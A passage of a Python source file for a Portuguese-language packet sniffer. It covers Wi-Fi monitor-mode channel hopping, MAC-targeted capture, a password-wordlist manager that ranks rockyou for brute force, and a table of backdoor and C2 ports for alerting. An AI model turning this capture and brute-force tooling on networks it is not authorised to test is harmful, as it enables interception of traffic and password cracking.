#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
==============================================================================
  ANALISADOR DE PACOTES — MODO ESCUTA v1.1  -  Servidor + Motor de Análise
==============================================================================

  Somente ESCUTA passiva: captura com tcpdump (modo monitor ou normal),
  decodifica L2 -> L7, gera estatísticas, alertas e a LEITURA FINAL da
  sessão (JSON/TXT/CSV com SHA-256 do pcap). Não transmite nenhum pacote.

  Somente biblioteca padrão do Python (nenhuma dependência externa).

  Uso (Kali Linux):
      sudo python3 analisador_escuta_server.py
      -> abra http://127.0.0.1:8090  (usuário/senha exibidos no terminal)
      python3 analisador_escuta_server.py --analisar-pcap arquivo.pcap --saida out.json

  Utilize apenas em redes e equipamentos que você administra ou tem
  autorização formal para analisar.
==============================================================================
"""

import argparse
import atexit
import base64
import collections
import csv
import hashlib
import hmac
import io
import ipaddress
import itertools
import json
import logging
import math
import os
import queue
import re
import secrets
import shutil
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

try:
    import pwd
except ImportError:  # pragma: no cover - não-Unix
    pwd = None

# ✅ Camada 7-8: Criptografia AES + Auditoria
try:
    from security_layers import CryptoManager, AuditLogger
    _CRYPTO_DISPONIVEL = True
except ImportError:
    _CRYPTO_DISPONIVEL = False
    logging.warning("security_layers não disponível (criptografia desativada)")

# 🔥 Wordlist Master: Seleção, Cache, Validação
try:
    from wordlist_master import (
        WordlistSelector, WordlistCache, WordlistValidator,
        WordlistMasterOrchestrator
    )
    _WORDLIST_MASTER_DISPONIVEL = True
except ImportError:
    _WORDLIST_MASTER_DISPONIVEL = False
    logging.warning("wordlist_master não disponível (funcionalidades de wordlist desativadas)")

VERSAO = "1.1"
NOME_APP = "Analisador de Pacotes — Modo Escuta"
ARQ_INTERFACE = "analisador_escuta_interface.html"
PREFIXO_SESSAO = "ESCUTA_"
PORTA_PADRAO = 8090

# =============================================================================
#  TABELAS DE REFERÊNCIA
# =============================================================================

LINKTYPES = {
    0: "BSD loopback (NULL)", 1: "Ethernet II (EN10MB)", 12: "Raw IP", 14: "Raw IP",
    101: "Raw IP", 108: "OpenBSD loopback", 113: "Linux cooked (SLL)",
    228: "Raw IPv4", 229: "Raw IPv6", 276: "Linux cooked v2 (SLL2)",
    105: "IEEE 802.11 (Wi-Fi)", 127: "802.11 + Radiotap (modo monitor)",
}

ETHERTYPES = {
    0x0800: "IPv4", 0x0806: "ARP", 0x86DD: "IPv6", 0x8100: "802.1Q VLAN",
    0x88A8: "802.1ad QinQ", 0x8035: "RARP", 0x888E: "EAPOL (802.1X)",
    0x88CC: "LLDP", 0x8847: "MPLS unicast", 0x8848: "MPLS multicast",
    0x8863: "PPPoE Discovery", 0x8864: "PPPoE Session", 0x0842: "Wake-on-LAN",
    0x88E5: "MACsec", 0x9000: "Loopback (CTP)", 0x0004: "802.2 LLC",
}

IP_PROTOS = {
    0: "HOPOPT", 1: "ICMP", 2: "IGMP", 4: "IP-in-IP", 6: "TCP", 17: "UDP",
    41: "IPv6 encapsulado", 43: "IPv6-Route", 44: "IPv6-Frag", 47: "GRE",
    50: "ESP (IPsec)", 51: "AH (IPsec)", 58: "ICMPv6", 59: "IPv6-NoNxt",
    60: "IPv6-Opts", 89: "OSPF", 103: "PIM", 112: "VRRP", 132: "SCTP",
}

PORTAS = {
    20: "ftp-data", 21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp", 53: "dns",
    67: "dhcp-servidor", 68: "dhcp-cliente", 69: "tftp", 80: "http", 88: "kerberos",
    110: "pop3", 111: "rpcbind", 123: "ntp", 135: "msrpc", 137: "netbios-ns",
    138: "netbios-dgm", 139: "netbios-ssn", 143: "imap", 161: "snmp",
    162: "snmp-trap", 389: "ldap", 443: "https", 445: "smb", 465: "smtps",
    500: "isakmp", 514: "syslog", 515: "printer", 587: "smtp-submission",
    631: "ipp", 636: "ldaps", 853: "dns-over-tls", 873: "rsync", 993: "imaps",
    995: "pop3s", 1080: "socks", 1194: "openvpn", 1433: "mssql", 1521: "oracle",
    1723: "pptp", 1883: "mqtt", 1900: "ssdp", 2049: "nfs", 2121: "ftp-alt",
    3128: "squid", 3306: "mysql", 3389: "rdp", 4444: "metasploit?", 5060: "sip",
    5353: "mdns", 5355: "llmnr", 5432: "postgresql", 5900: "vnc", 6379: "redis",
    6667: "irc", 8000: "http-alt", 8008: "http-alt", 8080: "http-proxy",
    8443: "https-alt", 8888: "http-alt", 9050: "tor-socks", 9200: "elasticsearch",
    11211: "memcached", 27017: "mongodb", 31337: "back-orifice?", 51820: "wireguard",
}

PORTAS_SUSPEITAS = {
    4444: "Metasploit (handler padrão)", 1337: "porta 'leet' (backdoors)",
    31337: "Back Orifice / 'elite'", 6666: "IRC/botnets", 6667: "IRC (C2 de botnets)",
    12345: "NetBus", 5555: "ADB / backdoors Android", 9001: "Tor ORPort",
    4443: "C2 alternativos", 8291: "MikroTik Winbox (alvo comum)",
}

ICMP_TIPOS = {
    0: "Echo Reply (resposta de ping)", 3: "Destino inalcançável", 4: "Source Quench",
    5: "Redirecionamento", 8: "Echo Request (ping)", 9: "Anúncio de roteador",
    10: "Solicitação de roteador", 11: "Tempo excedido (TTL)",
    12: "Problema de parâmetro", 13: "Timestamp", 14: "Timestamp Reply",
}
ICMP_INALCANCAVEL = {
    0: "Rede inalcançável", 1: "Host inalcançável", 2: "Protocolo inalcançável",
    3: "Porta inalcançável", 4: "Fragmentação necessária (DF ligado)",
    9: "Rede administrativamente proibida", 10: "Host administrativamente proibido",
    13: "Comunicação proibida por filtro",
}
ICMP6_TIPOS = {
    1: "Destino inalcançável", 2: "Pacote muito grande", 3: "Tempo excedido",
    4: "Problema de parâmetro", 128: "Echo Request (ping6)", 129: "Echo Reply (ping6)",
    130: "MLD Query", 131: "MLD Report", 133: "Router Solicitation",
    134: "Router Advertisement", 135: "Neighbor Solicitation",
    136: "Neighbor Advertisement", 137: "Redirect", 143: "MLDv2 Report",
}

DNS_TIPOS = {
    1: "A", 2: "NS", 5: "CNAME", 6: "SOA", 12: "PTR", 13: "HINFO", 15: "MX",
    16: "TXT", 28: "AAAA", 33: "SRV", 35: "NAPTR", 41: "OPT", 43: "DS",
    46: "RRSIG", 47: "NSEC", 48: "DNSKEY", 64: "SVCB", 65: "HTTPS", 99: "SPF",
    252: "AXFR", 255: "ANY", 257: "CAA",
}
DNS_RCODES = {0: "NOERROR", 1: "FORMERR", 2: "SERVFAIL", 3: "NXDOMAIN",
              4: "NOTIMP", 5: "REFUSED"}

TLS_VERSOES = {0x0300: "SSL 3.0", 0x0301: "TLS 1.0", 0x0302: "TLS 1.1",
               0x0303: "TLS 1.2", 0x0304: "TLS 1.3"}
TLS_CONTEUDO = {20: "ChangeCipherSpec", 21: "Alert", 22: "Handshake",
                23: "Application Data", 24: "Heartbeat"}
TLS_HANDSHAKE = {
    0: "Hello Request", 1: "Client Hello", 2: "Server Hello", 4: "New Session Ticket",
    8: "Encrypted Extensions", 11: "Certificate", 12: "Server Key Exchange",
    13: "Certificate Request", 14: "Server Hello Done", 15: "Certificate Verify",
    16: "Client Key Exchange", 20: "Finished",
}
TLS_CIFRAS = {
    0x1301: "TLS_AES_128_GCM_SHA256", 0x1302: "TLS_AES_256_GCM_SHA384",
    0x1303: "TLS_CHACHA20_POLY1305_SHA256",
    0xC02B: "ECDHE-ECDSA-AES128-GCM-SHA256", 0xC02C: "ECDHE-ECDSA-AES256-GCM-SHA384",
    0xC02F: "ECDHE-RSA-AES128-GCM-SHA256", 0xC030: "ECDHE-RSA-AES256-GCM-SHA384",
    0xCCA8: "ECDHE-RSA-CHACHA20-POLY1305", 0xCCA9: "ECDHE-ECDSA-CHACHA20-POLY1305",
    0x009C: "RSA-AES128-GCM-SHA256", 0x009D: "RSA-AES256-GCM-SHA384",
    0x002F: "RSA-AES128-SHA", 0x0035: "RSA-AES256-SHA", 0x000A: "RSA-3DES-EDE-CBC-SHA",
    0x0005: "RSA-RC4-128-SHA", 0x00FF: "TLS_EMPTY_RENEGOTIATION_INFO_SCSV",
}
TLS_EXTENSOES = {0: "server_name", 5: "status_request", 10: "supported_groups",
                 11: "ec_point_formats", 13: "signature_algorithms", 16: "ALPN",
                 18: "signed_cert_timestamp", 21: "padding", 22: "encrypt_then_mac",
                 23: "extended_master_secret", 35: "session_ticket", 41: "pre_shared_key",
                 42: "early_data", 43: "supported_versions", 45: "psk_key_exchange_modes",
                 49: "post_handshake_auth", 51: "key_share", 65281: "renegotiation_info"}

DHCP_TIPOS = {1: "DISCOVER", 2: "OFFER", 3: "REQUEST", 4: "DECLINE", 5: "ACK",
              6: "NAK", 7: "RELEASE", 8: "INFORM"}

OUI = {
    "00:50:56": "VMware", "00:0c:29": "VMware", "00:05:69": "VMware",
    "08:00:27": "VirtualBox (Oracle)", "0a:00:27": "VirtualBox (host-only)",
    "52:54:00": "QEMU/KVM", "00:16:3e": "Xen", "00:15:5d": "Microsoft Hyper-V",
    "b8:27:eb": "Raspberry Pi", "dc:a6:32": "Raspberry Pi", "e4:5f:01": "Raspberry Pi",
    "00:00:0c": "Cisco", "00:1d:a1": "Cisco", "00:1b:21": "Intel", "3c:fd:fe": "Intel",
    "00:e0:4c": "Realtek", "f0:18:98": "Apple", "3c:22:fb": "Apple", "8c:85:90": "Apple",
    "00:1a:11": "Google", "f4:f5:d8": "Google", "00:25:90": "Supermicro",
    "18:fe:34": "Espressif (IoT)", "24:0a:c4": "Espressif (IoT)", "00:0d:3a": "Microsoft",
    "b4:fb:e4": "Ubiquiti", "74:83:c2": "Ubiquiti", "cc:2d:e0": "MikroTik", "4c:5e:0c": "MikroTik",
    "50:c7:bf": "TP-Link", "c0:4a:00": "TP-Link",
}

TIPO_PACOTE_SLL = {0: "Para este host", 1: "Broadcast", 2: "Multicast",
                   3: "Para outro host", 4: "Enviado (saída)"}

METODOS_HTTP = (b"GET ", b"POST ", b"PUT ", b"DELETE ", b"HEAD ", b"OPTIONS ",
                b"PATCH ", b"CONNECT ", b"TRACE ", b"M-SEARCH ", b"NOTIFY ")

PROTOS_CONHECIDOS = {
    "eth", "sll", "vlan", "arp", "ip", "ipv6", "icmp", "icmpv6", "igmp", "tcp", "udp",
    "dns", "mdns", "llmnr", "http", "tls", "ssh", "ftp", "smtp", "pop", "imap", "telnet",
    "dhcp", "ntp", "ssdp", "quic", "smb", "rdp", "sip", "snmp", "syslog", "netbios",
    "irc", "gre", "esp", "ospf", "sctp", "lldp", "stp", "dados", "wlan", "eapol",
}

# =============================================================================
#  UTILITÁRIOS
# =============================================================================


def agora_iso():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]


def fmt_ts(ts):
    return datetime.fromtimestamp(ts).strftime("%Y-%m-%d %H:%M:%S.%f")


def mac_str(b):
    return ":".join(f"{x:02x}" for x in b)


def ascii_legivel(b, n=None):
    if n is not None:
        b = b[:n]
    return "".join(chr(c) if 32 <= c < 127 else "." for c in b)


def hexdump(raw, largura=16, limite=None):
    """Hexdump estilo `tcpdump -XX` / Wireshark: offset | hex | ascii."""
    linhas = []
    dados = raw if limite is None else raw[:limite]
    for i in range(0, len(dados), largura):
        bloco = dados[i:i + largura]
        hx = " ".join(f"{c:02x}" for c in bloco)
        if largura == 16 and len(bloco) > 8:
            hx = hx[:23] + " " + hx[23:]
        linhas.append(f"{i:04x}  {hx:<49}  {ascii_legivel(bloco)}")
    if limite is not None and len(raw) > limite:
        linhas.append(f"....  (+{len(raw) - limite} bytes)")
    return "\n".join(linhas)


def entropia(s):
    if not s:
        return 0.0
    c = collections.Counter(s)
    n = len(s)
    return -sum((v / n) * math.log2(v / n) for v in c.values())


def mascarar(segredo):
    if not segredo:
        return ""
    return segredo[0] + "*" * (len(segredo) - 1) + f" ({len(segredo)} caracteres)"


def fabricante(mac):
    m = mac.lower()
    if m == "ff:ff:ff:ff:ff:ff":
        return "Broadcast"
    if m == "00:00:00:00:00:00":
        return "Nulo / loopback"
    if m.startswith("01:00:5e"):
        return "Multicast IPv4"
    if m.startswith("33:33"):
        return "Multicast IPv6"
    if m.startswith("01:80:c2"):
        return "STP/LLDP (IEEE)"
    if m.startswith("02:42"):
        return "Docker (bridge)"
    nome = OUI.get(m[:8])
    if nome:
        return nome
    try:
        if int(m[:2], 16) & 0x02:
            return "Administrado localmente (aleatório/virtual)"
    except ValueError:
        pass
    return "Desconhecido"


def tipo_mac(mac):
    if mac == "ff:ff:ff:ff:ff:ff":
        return "Broadcast"
    try:
        return "Multicast" if int(mac[:2], 16) & 0x01 else "Unicast"
    except ValueError:
        return "?"


def so_por_ttl(ttl):
    """Fingerprint passivo grosseiro baseado no TTL inicial provável."""
    if ttl is None:
        return ""
    if ttl <= 64:
        return f"Linux/Unix/macOS (TTL inicial 64, ~{64 - ttl} saltos)"
    if ttl <= 128:
        return f"Windows (TTL inicial 128, ~{128 - ttl} saltos)"
    return f"Roteador/Solaris/rede (TTL inicial 255, ~{255 - ttl} saltos)"


def checksum16(dados):
    if len(dados) % 2:
        dados += b"\x00"
    s = sum(struct.unpack(f"!{len(dados) // 2}H", dados))
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return (~s) & 0xFFFF


def eh_grease(v):
    return (v & 0x0F0F) == 0x0A0A and (v >> 8) == (v & 0xFF)


def servico(porta):
    return PORTAS.get(porta, "")


def pasta_area_de_trabalho():
    """~/Área de trabalho do usuário real (respeita sudo)."""
    home = Path.home()
    sudo_user = os.environ.get("SUDO_USER")
    if pwd and hasattr(os, "geteuid") and os.geteuid() == 0 and sudo_user and sudo_user != "root":
        try:
            home = Path(pwd.getpwnam(sudo_user).pw_dir)
        except KeyError:
            pass
    return home / "Área de trabalho"


def ajustar_dono(caminho):
    """Se rodando via sudo, devolve a posse dos arquivos ao usuário real."""
    sudo_user = os.environ.get("SUDO_USER")
    if not (pwd and sudo_user and sudo_user != "root" and os.geteuid() == 0):
        return
    try:
        info = pwd.getpwnam(sudo_user)
        caminho = Path(caminho)
        alvos = [caminho] + (list(caminho.rglob("*")) if caminho.is_dir() else [])
        for a in alvos:
            os.chown(a, info.pw_uid, info.pw_gid)
    except (KeyError, OSError):
        pass


# =============================================================================
#  GERENCIAMENTO DE WORDLISTS E CACHE
# =============================================================================

class WordlistManager:
    """Gerenciador de wordlists com cache inteligente para análise de senhas."""

    def __init__(self):
        self.cache_dir = "/tmp/wordlist_cache"
        self.cache_memoria = {}
        self.wordlists = {
            "rockyou": "/usr/share/wordlists/rockyou.txt",
            "fasttrack": "/usr/share/wordlists/fasttrack.txt",
            "common": "/usr/share/wordlists/common.txt",
            "passwords": "/usr/share/wordlists/passwords.txt",
        }
        # Criar diretório de cache se não existir
        try:
            os.makedirs(self.cache_dir, exist_ok=True)
        except (OSError, PermissionError):
            logging.warning(f"Não foi possível criar {self.cache_dir}")

    def listar_wordlists_disponiveis(self):
        """
        Lista todas as wordlists disponíveis no sistema.

        Returns:
            dict: Dicionário com metadados das wordlists disponíveis
                  {nome: {caminho, tamanho_mb, senhas}}
        """
        disponiveis = {}
        for nome, caminho in self.wordlists.items():
            if os.path.exists(caminho):
                try:
                    tamanho = os.path.getsize(caminho)
                    linhas = sum(1 for _ in open(caminho, 'r', errors='ignore'))
                    disponiveis[nome] = {
                        "caminho": caminho,
                        "tamanho_mb": round(tamanho / (1024 * 1024), 2),
                        "senhas": linhas,
                        "disponivel": True
                    }
                except (OSError, IOError) as e:
                    logging.warning(f"Erro ao ler wordlist {nome}: {e}")
        return disponiveis

    def carregar_wordlist(self, nome, usar_cache=True):
        """
        Carrega wordlist (com cache em memória).

        Args:
            nome (str): Nome da wordlist
            usar_cache (bool): Se True, carrega em memória; se False, retorna caminho

        Returns:
            list or str: Lista de senhas (se usar_cache=True) ou caminho do arquivo

        Raises:
            ValueError: Se wordlist é desconhecida
            FileNotFoundError: Se wordlist não existe no sistema
        """
        if nome not in self.wordlists:
            raise ValueError(f"Wordlist desconhecida: {nome}")

        caminho = self.wordlists[nome]
        if not os.path.exists(caminho):
            raise FileNotFoundError(f"Wordlist não encontrada: {caminho}")

        # Usar cache em memória
        if usar_cache:
            # Verificar se já está em cache
            if nome in self.cache_memoria:
                logging.info(f"Wordlist {nome} carregada do cache em memória")
                return self.cache_memoria[nome]

            # Carregar arquivo e cachear
            try:
                with open(caminho, 'r', errors='ignore') as f:
                    senhas = [linha.strip() for linha in f if linha.strip()]
                self.cache_memoria[nome] = senhas
                logging.info(f"Wordlist {nome} carregada em memória ({len(senhas)} senhas)")
                return senhas
            except (OSError, IOError) as e:
                raise FileNotFoundError(f"Erro ao ler {caminho}: {e}")

        return caminho  # Retornar caminho se não usar cache

    def priorizar_wordlist(self, senha_alvo_comprimento=8):
        """
        Retorna wordlists em ordem de prioridade para brute force.
        Prioriza wordlists com senhas mais curtas (mais comuns).

        Args:
            senha_alvo_comprimento (int): Comprimento esperado da senha

        Returns:
            list: Nomes de wordlists em ordem de prioridade
        """
        # Prioridade: senhas curtas primeiro (mais comuns no brute force)
        return ["rockyou", "fasttrack", "common", "passwords"]

    def validar_wordlist(self, caminho):
        """
        Valida que wordlist é legível e contém dados válidos.

        Args:
            caminho (str): Caminho do arquivo

        Returns:
            bool: True se válida, False caso contrário
        """
        if not os.path.isfile(caminho):
            return False
        try:
            with open(caminho, 'r', errors='ignore') as f:
                primeira_linha = next(f, None)
                return primeira_linha is not None
        except (OSError, IOError):
            return False

    def obter_estatisticas(self):
        """
        Obtém estatísticas das wordlists disponíveis.

        Returns:
            dict: Estatísticas de tamanho, quantidade de senhas, etc
        """
        stats = {
            "total_wordlists": len(self.wordlists),
            "wordlists_disponíveis": 0,
            "tamanho_total_mb": 0,
            "senhas_totais": 0,
            "cache_memoria_items": len(self.cache_memoria),
            "detalhes": {}
        }

        disponíveis = self.listar_wordlists_disponiveis()
        for nome, info in disponíveis.items():
            stats["wordlists_disponíveis"] += 1
            stats["tamanho_total_mb"] += info["tamanho_mb"]
            stats["senhas_totais"] += info["senhas"]
            stats["detalhes"][nome] = info

        stats["tamanho_total_mb"] = round(stats["tamanho_total_mb"], 2)
        return stats

    def limpar_cache(self):
        """
        Limpa o cache de wordlists em memória.
        """
        tamanho_antes = len(self.cache_memoria)
        self.cache_memoria.clear()
        logging.info(f"Cache limpo: {tamanho_antes} wordlists removidas da memória")

    def estimar_tempo_brute_force(self, wordlist_nome, tentativas_por_segundo=1000):
        """
        Estima o tempo para fazer brute force com uma wordlist.

        Args:
            wordlist_nome (str): Nome da wordlist
            tentativas_por_segundo (int): Velocidade de hash (padrão 1000 h/s)

        Returns:
            dict: Tempo estimado em diferentes unidades
        """
        try:
            disponíveis = self.listar_wordlists_disponiveis()
            if wordlist_nome not in disponíveis:
                return None

            senhas_total = disponíveis[wordlist_nome]["senhas"]
            segundos = senhas_total / tentativas_por_segundo

            minutos = segundos / 60
            horas = minutos / 60
            dias = horas / 24

            return {
                "segundos": round(segundos, 2),
                "minutos": round(minutos, 2),
                "horas": round(horas, 2),
                "dias": round(dias, 2),
                "total_senhas": senhas_total,
                "tentativas_por_segundo": tentativas_por_segundo
            }
        except (KeyError, ValueError):
            return None


# =============================================================================
#  LOG ESTRUTURADO
# =============================================================================


class FiltroCategoria(logging.Filter):
    def filter(self, record):
        if not hasattr(record, "cat"):
            record.cat = "SISTEMA"
        return True


class MemoriaLog(logging.Handler):
    """Mantém os últimos N eventos de log para a interface web."""

    def __init__(self, maximo=2000):
        super().__init__()
        self.itens = collections.deque(maxlen=maximo)
        self.prox = 1
        self.trava = threading.Lock()

    def emit(self, record):
        with self.trava:
            self.itens.append({
                "id": self.prox,
                "ts": datetime.fromtimestamp(record.created).strftime("%Y-%m-%d %H:%M:%S.%f")[:-3],
                "nivel": record.levelname,
                "categoria": getattr(record, "cat", "SISTEMA"),
                "mensagem": record.getMessage(),
            })
            self.prox += 1

    def desde(self, ident):
        with self.trava:
            return [i for i in self.itens if i["id"] > ident]


FORMATO_LOG = logging.Formatter(
    "%(asctime)s.%(msecs)03d | %(levelname)-7s | %(cat)-8s | %(message)s",
    datefmt="%Y-%m-%d %H:%M:%S")


def configurar_log(pasta_logs, verbose=False):
    log = logging.getLogger("analisador")
    log.setLevel(logging.DEBUG)
    log.propagate = False
    log.addFilter(FiltroCategoria())
    console = logging.StreamHandler(sys.stdout)
    console.setLevel(logging.DEBUG if verbose else logging.INFO)
    console.setFormatter(FORMATO_LOG)
    console.addFilter(FiltroCategoria())
    log.addHandler(console)
    memoria = MemoriaLog()
    memoria.setLevel(logging.INFO)
    memoria.addFilter(FiltroCategoria())
    log.addHandler(memoria)
    if pasta_logs:
        try:
            Path(pasta_logs).mkdir(parents=True, exist_ok=True)
            fh = logging.FileHandler(Path(pasta_logs) / "servidor.log", encoding="utf-8")
            fh.setLevel(logging.DEBUG)
            fh.setFormatter(FORMATO_LOG)
            fh.addFilter(FiltroCategoria())
            log.addHandler(fh)
        except OSError as e:
            log.warning(f"Não foi possível criar log do servidor: {e}")
    return log, memoria


def L(cat):
    return {"cat": cat}


# =============================================================================
#  DECODIFICADOR DE PROTOCOLOS (L2 -> L7)
# =============================================================================


def camada(protocolo, offset, tamanho, campos):
    return {"protocolo": protocolo, "offset": offset, "tamanho": tamanho, "campos": campos}


# AJUDA_MON_V1
def _iw_interfaces():
    if not shutil.which("iw"):
        return []
    try:
        out = subprocess.run(["iw", "dev"], capture_output=True, text=True, timeout=5).stdout
    except (OSError, subprocess.SubprocessError):
        return []
    res, cur, phy = [], None, ""
    for ln in out.splitlines():
        t = ln.strip()
        m = re.match(r"phy#(\d+)", t)
        if m:
            phy = "phy" + m.group(1)
            continue
        m = re.match(r"Interface\s+(\S+)", t)
        if m:
            cur = {"nome": m.group(1), "tipo": "", "canal": None, "freq": None, "phy": phy}
            res.append(cur)
            continue
        if cur is None:
            continue
        m = re.match(r"type\s+(\S+)", t)
        if m:
            cur["tipo"] = m.group(1)
            continue
        m = re.match(r"channel\s+(\d+)\s+\((\d+)", t)
        if m:
            cur["canal"], cur["freq"] = int(m.group(1)), int(m.group(2))
    return res


def _iface_monitor(nome):
    return any(i["nome"] == nome and i["tipo"] == "monitor" for i in _iw_interfaces())


RE_IFACE = re.compile(r"[A-Za-z0-9_.:@\-]{1,32}")
_CACHE_PHY = {}


def _phy_de(iface, phy):
    try:
        return Path(f"/sys/class/net/{iface}/phy80211/name").read_text().strip() or phy
    except OSError:
        return phy


def _banda(freq):
    return "2.4" if freq < 3000 else ("5" if freq < 5925 else "6")


def canais_suportados(phy):
    """Canais 2,4/5 GHz da placa, lidos da seção Frequencies de `iw phy <phy> info`."""
    c = _CACHE_PHY.get(phy)
    if c and time.time() - c[0] < 30:
        return c[1]
    if not re.fullmatch(r"[A-Za-z0-9_\-]{1,32}", phy or "") or not shutil.which("iw"):
        return []
    try:
        out = subprocess.run(["iw", "phy", phy, "info"], capture_output=True, text=True, timeout=5).stdout
    except (OSError, subprocess.SubprocessError):
        return []
    res, vistos = [], set()
    for ln in out.splitlines():
        m = re.match(r"\s*\*\s+(\d+(?:\.\d+)?)\s+MHz\s+\[(\d+)\](.*)", ln)
        if not m:
            continue
        freq, canal, resto = int(float(m.group(1))), int(m.group(2)), m.group(3)
        if freq in vistos or _banda(freq) == "6":
            continue
        vistos.add(freq)
        res.append({"canal": canal, "freq": freq, "banda": _banda(freq), "radar": "radar" in resto,
                    "desativado": "disabled" in resto})
    _CACHE_PHY[phy] = (time.time(), res)
    return res


def _wifi_iface(nome):
    if not RE_IFACE.fullmatch(nome or ""):
        raise ValueError(f"Interface inválida: {nome!r}")
    wl = {i["nome"]: i for i in _iw_interfaces()}
    if nome not in wl:
        raise ValueError(f"Interface Wi-Fi inválida: {nome!r}. Disponíveis: {', '.join(wl) or 'nenhuma'}")
    i = wl[nome]
    i["canais"] = canais_suportados(_phy_de(nome, i["phy"]))
    return i


def aplicar_canal(nome, canal, pre=(), verificar=True):
    """Fixa o canal de uma placa em modo monitor e confirma relendo `iw dev`."""
    i = _wifi_iface(nome)
    if i["tipo"] != "monitor":
        raise ValueError(f"{nome} não está em modo monitor: o canal só pode ser fixado em modo monitor")
    try:
        canal = int(canal)
    except (TypeError, ValueError):
        raise ValueError(f"Canal inválido: {canal!r}")
    validos = [c["canal"] for c in i["canais"] if not c["desativado"]]
    if not validos:
        raise RuntimeError(f"Não foi possível obter os canais suportados pela placa {nome} (iw phy ... info)")
    if canal not in validos:
        raise ValueError(f"Canal {canal} não é suportado/permitido pela placa {nome}. Suportados: {', '.join(map(str, validos))}")
    r = subprocess.run(list(pre) + ["iw", "dev", nome, "set", "channel", str(canal)], capture_output=True, text=True, timeout=10)
    if r.returncode != 0:
        raise RuntimeError(f"a placa não aceitou o canal {canal}: {(r.stderr or r.stdout).strip()[:200]}")
    if not verificar:
        return i
    atual = next((x for x in _iw_interfaces() if x["nome"] == nome), {})
    if atual.get("canal") != canal:
        raise RuntimeError(f"a placa não aceitou o canal {canal} (o iw continua mostrando canal {atual.get('canal') or '?'})")
    return atual


class SaltadorCanal:
    """Varredura de canais (hop) em thread própria, ligada ao ciclo de vida da escuta."""

    def __init__(self, nome, canais, intervalo, pre, log, ativo):
        self.nome, self.canais, self.intervalo, self.pre, self.log, self.ativo = nome, canais, intervalo, list(pre), log, ativo
        self.evento = threading.Event()
        self.canal, self.saltos, self.erro = None, 0, None
        self.thread = threading.Thread(target=self._loop, daemon=True, name="hop-canal")

    def iniciar(self):
        self.thread.start()
        return self

    def _loop(self):
        falhas, i = 0, 0
        while not self.evento.is_set() and self.ativo():
            c = self.canais[i % len(self.canais)]
            i += 1
            try:
                ok = subprocess.run(self.pre + ["iw", "dev", self.nome, "set", "channel", str(c)],
                                    capture_output=True, text=True, timeout=5).returncode == 0
            except (OSError, subprocess.SubprocessError):
                ok = False
            if ok:
                self.canal, falhas = c, 0
                self.saltos += 1
            else:
                falhas += 1
                if falhas >= 5:
                    self.erro = f"varredura interrompida: a placa recusou 5 trocas seguidas (último canal tentado {c})"
                    self.log.error(self.erro, extra=L("CANAL"))
                    break
            self.evento.wait(self.intervalo)

    def parar(self):
        self.evento.set()
        if self.thread.is_alive() and self.thread is not threading.current_thread():
            self.thread.join(timeout=self.intervalo + 6)

    def estado(self):
        return {"ativo": self.thread.is_alive(), "interface": self.nome, "canal": self.canal, "canais": self.canais,
                "intervalo": self.intervalo, "saltos": self.saltos, "erro": self.erro}


RE_MAC = re.compile(r"(?:[0-9a-f]{2}([:-])(?:[0-9a-f]{2}\1){4}[0-9a-f]{2}|(?:[0-9a-f]{4}\.){2}[0-9a-f]{4}|[0-9a-f]{12})")
MAX_ALVOS = 16


def normalizar_mac(txt):
    t = str(txt).strip().lower()
    if not RE_MAC.fullmatch(t):
        raise ValueError(f"MAC inválido: {str(txt)[:40]!r} (use aa:bb:cc:dd:ee:ff, aa-bb-cc-dd-ee-ff ou aabb.ccdd.eeff)")
    h = re.sub(r"[:.\-]", "", t)
    return ":".join(h[i:i + 2] for i in range(0, 12, 2))


def normalizar_alvos(macs):
    if isinstance(macs, str):
        macs = [x for x in re.split(r"[\s,;]+", macs) if x]
    if not isinstance(macs, (list, tuple)):
        raise ValueError("macs deve ser uma lista")
    out = []
    for m in macs:
        n = normalizar_mac(m)
        if n not in out:
            out.append(n)
    if len(out) > MAX_ALVOS:
        raise ValueError(f"No máximo {MAX_ALVOS} MACs alvo")
    return out


def macs_do_pacote(p):
    """Todos os MACs em qualquer papel L2: 802.11 addr1-4/BSSID, Ethernet src/dst, SLL origem, ARP."""
    c = p["camadas"]
    l2 = c.get("l2", {}).get("campos", {})
    s = {l2.get(k) for k in ("mac_origem", "mac_destino", "bssid")}
    s.update(l2.get("enderecos_80211", ()))
    l3 = c.get("l3", {})
    if l3.get("protocolo") == "ARP":
        s.update((l3["campos"].get("mac_remetente"), l3["campos"].get("mac_alvo")))
    s.discard(None)
    return s


class Decodificador:
    """Decodificação sem estado: bytes brutos -> dicionário estruturado."""

    def __init__(self):
        self.portas_dns = {53, 5353, 5355}
        self.portas_ftp = {21, 2121}
        self.portas_texto = {
            21: "FTP", 2121: "FTP", 25: "SMTP", 587: "SMTP", 110: "POP3", 143: "IMAP",
            23: "Telnet", 6667: "IRC", 514: "Syslog", 5060: "SIP",
        }

    # ------------------------------------------------------------------ API
    def decodificar(self, raw, linktype, ts, tam_original):
        p = {
            "ts": ts, "timestamp": fmt_ts(ts), "tamanho": tam_original,
            "capturado": len(raw), "linktype": linktype, "protos": [],
            "protocolo": "Desconhecido", "camadas": {}, "resumo": {},
            "alertas": [], "erros": [], "payload_offset": None, "payload_tamanho": 0,
        }
        try:
            off, etype = self._l2(raw, linktype, p)
            if etype is not None:
                self._l3(raw, off, etype, p)
        except (struct.error, IndexError, ValueError) as e:
            p["erros"].append(f"Pacote truncado/malformado: {e}")
        return p

    # ------------------------------------------------------------------ L2
    def _l2(self, raw, lt, p):
        if lt == 1:
            return self._ethernet(raw, p)
        if lt == 276:  # SLL2
            proto, _res, ifidx, arphrd, ptype, alen = struct.unpack("!HHIHBB", raw[:12])
            addr = raw[12:12 + min(alen, 8)]
            try:
                ifname = socket.if_indextoname(ifidx)
            except (OSError, AttributeError):
                ifname = f"if#{ifidx}"
            mac = mac_str(addr) if alen == 6 else addr.hex()
            campos = {
                "tipo_cabecalho": "Linux cooked capture v2 (interface 'any')",
                "interface": ifname, "indice_interface": ifidx,
                "direcao": TIPO_PACOTE_SLL.get(ptype, str(ptype)),
                "arphrd": arphrd, "mac_origem": mac,
                "fabricante_origem": fabricante(mac) if alen == 6 else "",
                "mac_destino": "(não presente no SLL)",
